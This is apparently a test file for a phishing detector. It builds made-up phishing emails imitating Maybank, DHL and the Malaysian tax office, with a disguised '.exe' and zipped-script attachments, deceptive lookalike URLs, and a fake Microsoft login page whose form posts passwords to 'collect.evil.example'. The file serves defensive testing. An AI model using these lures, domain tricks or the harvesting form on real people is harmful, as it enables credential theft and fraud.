"""Phishing: made-up messages and names only. No link is opened and no DNS question is sent."""
import io
import socket
import zipfile
from email.message import EmailMessage

import pytest

from aegis import phishing as P


@pytest.fixture(autouse=True)
def no_network(monkeypatch):
    def refuse(*a, **k):
        raise AssertionError("the analysis must not use the network")
    monkeypatch.setattr(socket.socket, "connect", refuse)
    monkeypatch.setattr(socket, "getaddrinfo", refuse)


def mail(sender, subject, html="", text="", auth="", reply="", files=()):
    m = EmailMessage()
    m["From"], m["To"], m["Subject"] = sender, "Teacher <teacher@school.example>", subject
    if auth:
        m["Authentication-Results"] = auth
    if reply:
        m["Reply-To"] = reply
    m.set_content(text or "see below")
    if html:
        m.add_alternative(html, subtype="html")
    for name, data in files:
        m.add_attachment(data, maintype="application", subtype="octet-stream", filename=name)
    return m.as_bytes()


def codes(r):
    return {s.code for s in r.signs}


def zipped(name):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        z.writestr(name, "harmless test")
    return b.getvalue()


BAD = {
    "bank": (mail("Maybank2u Security <alert@maybank2u-secure.top>", "Your account will be suspended within 24 hours", '<a href="http://maybank2u-secure.top/login">https://www.maybank2u.com.my</a> verify your account',
                  auth="mx.school.example; spf=fail; dkim=none; dmarc=fail"), {"auth-dmarc", "from-imitates", "link-mismatch"}),
    "parcel": (mail("DHL Express <dhl.delivery@gmail.com>", "Final notice: parcel on hold", '<a href="https://bit.ly/x1">Pay now</a> confirm your payment details', reply="x@yandex.com"), {"from-brand", "reply-elsewhere", "url-short"}),
    "invoice": (mail("Accounts <billing@vendor.example>", "Invoice", text="Please see attached", files=[("invoice.pdf.exe", b"MZ")]), {"file-double", "file-program"}),
    "archive": (mail("Accounts <billing@vendor.example>", "Urgent: new bank account number", text="bank details have changed, reply immediately", files=[("scan.zip", zipped("scan.js"))]), {"file-archive-program"}),
    "malay": (mail("LHDN Bayaran <refund@hasil-gov.online>", "Bantuan tunai: sahkan maklumat akaun anda segera", '<a href="https://hasil-gov.online/tac">Klik</a> Masukkan TAC. Akaun akan digantung', auth="mx; spf=pass; dkim=pass; dmarc=pass"), {"from-imitates", "url-imitates"}),
    "webfile": (mail("IT <it@school.example>", "Mailbox full", text="open the file", files=[("mailbox.html", b'<form action="https://x.example"><input type="password">')], auth="mx; dmarc=fail"), {"file-web-login", "auth-dmarc"}),
}
GOOD = {
    "colleague": mail("Head of Science <science@school.example>", "Meeting on Friday", text="We meet at 10 in room 4. https://school.example/timetable", auth="mx; spf=pass; dkim=pass; dmarc=pass"),
    "real paypal": mail("PayPal <service@paypal.com>", "Receipt for your payment", '<a href="https://www.paypal.com/activity">View on paypal.com</a>', auth="mx; spf=pass; dkim=pass; dmarc=pass"),
    "newsletter": mail("The Star <news@thestar.com.my>", "Morning news", '<a href="https://click.thestar.com.my/r/1">Read more</a>', auth="mx; spf=pass; dkim=pass; dmarc=pass"),
    "pdf": mail("Office <office@school.example>", "Exam list", text="attached", files=[("exam list 2027.pdf", b"%PDF-1.4")], auth="mx; spf=pass; dkim=pass; dmarc=pass"),
    "real bank": mail("Maybank <no-reply@maybank2u.com.my>", "Your statement is ready", '<a href="https://www.maybank2u.com.my/">www.maybank2u.com.my</a>', auth="mx; dkim=pass; dmarc=pass"),
}


@pytest.mark.parametrize("name", BAD)
def test_phishing_messages_are_recognised(name):
    raw, want = BAD[name]
    r = P.analyse_email(raw)
    assert r.verdict == "phishing", r.text()
    assert want <= codes(r), codes(r)


@pytest.mark.parametrize("name", GOOD)
def test_honest_messages_stay_quiet(name):
    r = P.analyse_email(GOOD[name])
    assert r.verdict == "no signs found", r.text()
    assert "not proof" in r.text()                              # never sold as safe


@pytest.mark.parametrize("url,code", [
    ("http://paypal.com@evil.example/login", "url-at"), ("http://203.0.113.9/bank", "url-ip"), ("https://paypa1.com/", "url-imitates"), ("https://rnicrosoft.com/", "url-imitates"),
    ("https://maybank2u.com.my.verify-login.example/", "url-imitates"), ("https://xn--pypal-4ve.com/", "url-lookalike-letters"), ("https://tinyurl.com/abc", "url-short"),
    ("https://www.google.com/url?q=1&url=https://evil.example/", "url-hop"), ("data:text/html,<form>", "url-scheme"), ("https://faceboook.com", "url-imitates"), ("https://secure-paypal-login.example/", "url-imitates")])
def test_tricky_addresses(url, code):
    assert code in codes(P.analyse_url(url))


@pytest.mark.parametrize("url", ["https://www.maybank2u.com.my/home", "https://accounts.google.com/signin", "https://www.moe.gov.my/", "https://github.com/login", "https://www.pineapple.com/", "https://amazonia.org/", "https://smk.edu.my/",
                                 "https://en.wikipedia.org/wiki/PayPal", "https://login.microsoftonline.com/common", "https://www.bnm.gov.my/", "https://shop.example/pay", "https://facebookmail.com/", "https://www.thestar.com.my/news"])
def test_real_addresses_stay_quiet(url):
    r = P.analyse_url(url)
    assert r.verdict == "no signs found" and r.score <= 10, r.text()


def test_own_domain_is_protected():
    assert P.imitates("smkgajahberan9.edu.my", ("smkgajahberang.edu.my",)) == "smkgajahberang.edu.my"
    assert P.imitates("smkgajahberang.edu.my", ("smkgajahberang.edu.my",)) == ""


def test_lookalikes_use_dns_only_and_say_what_is_unknown():
    real = {"myschool.edu.my": {"A": ["192.0.2.1"]}, "myschoo1.edu.my": {"A": ["198.51.100.7"], "MX": ["mail.evil.example"]}, "myschool.net": {"A": ["192.0.2.1"]}, "myschool.com": {"error": "Timeout"}}
    hits, note = P.lookalikes("https://www.myschool.edu.my/", lookup=lambda n: real.get(n, {}))
    by = {h["name"]: h for h in hits}
    assert by["myschoo1.edu.my"]["risk"] == "high" and by["myschool.net"]["probably_yours"]
    assert "1 NOT answered" in note
    v = P.variants("myschool.edu.my")
    assert "myshcool.edu.my" in v and any(n.startswith("xn--") for n in v) and "myschool.edu.my" not in v and len(v) <= 500


def test_phishing_page_on_a_site():
    bad = '<title>Microsoft - Sign in</title><form action="https://collect.evil.example/p" method="post"><input name="u"><input type="password" name="p"></form>'
    assert {r for r, *_ in P.page_signs("https://hacked.example/x.html", bad)} == {"phish:password-sent-away", "phish:brand-login"}
    ok = '<title>School portal</title><form action="/login" method="post"><input name="u"><input type="password" name="p"></form>'
    assert P.page_signs("https://portal.school.example/", ok) == []
